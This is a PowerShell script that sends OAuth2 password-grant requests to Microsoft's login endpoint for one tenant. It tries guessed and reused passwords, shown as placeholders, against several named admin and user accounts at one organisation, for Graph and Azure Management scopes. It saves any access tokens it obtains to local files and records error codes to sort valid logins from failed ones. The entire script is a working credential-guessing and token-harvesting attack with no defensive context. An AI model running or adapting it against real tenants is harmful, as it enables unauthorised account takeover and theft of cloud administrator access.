$ErrorActionPreference='Continue'
$T='074e3f93-4944-43f3-9f8d-6847e6bd7e04'
$CID='04b07795-8ddb-461a-bbee-02f9e1bf7b46'
function ROPC($u,$p,$scope){
 $b=@{client_id=$CID;username=$u;password=$p;scope=$scope;grant_type='password'}
 try{
  $r=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b -TimeoutSec 25
  "OK $u [$scope] toklen=$($r.access_token.Length) amr=$($r.token_type)"
  [IO.File]::WriteAllText("C:\Temp\i267\tok_"+($u -replace '[^a-z0-9]','_')+"_"+($scope.Substring(0,4))+".tok",$r.access_token)
 }catch{
  $e=$_.Exception.Response; $msg=''
  if($e){ $sr=New-Object IO.StreamReader($e.GetResponseStream()); $msg=$sr.ReadToEnd() }
  else { $msg=$_.Exception.Message }
  $code=''; if($msg -match '"error":"([^"]+)"'){$code=$Matches[1]}; if($msg -match 'AADSTS\d+'){$code=$Matches[0]}
  "FAIL $u [$scope] $code"
 }
}
foreach($u in 'cloudadmin@mizanchain.onmicrosoft.com','cloudadmin@mizanchain.com','j.doe@mizanchain.com','n.tanaka@mizanchain.com'){
 foreach($p in '<cloudadmin password>','<guessed password 1>'){
   ROPC $u $p 'https://graph.microsoft.com/.default'
 }
}
ROPC 'cloudadmin@mizanchain.onmicrosoft.com' '<cloudadmin password>' 'https://management.azure.com/.default'
ROPC 'cloudadmin@mizanchain.com' '<cloudadmin password>' 'https://management.azure.com/.default'
ROPC 'cloudadmin@mizanchain.onmicrosoft.com' '<svc_deploy password>' 'https://management.azure.com/.default'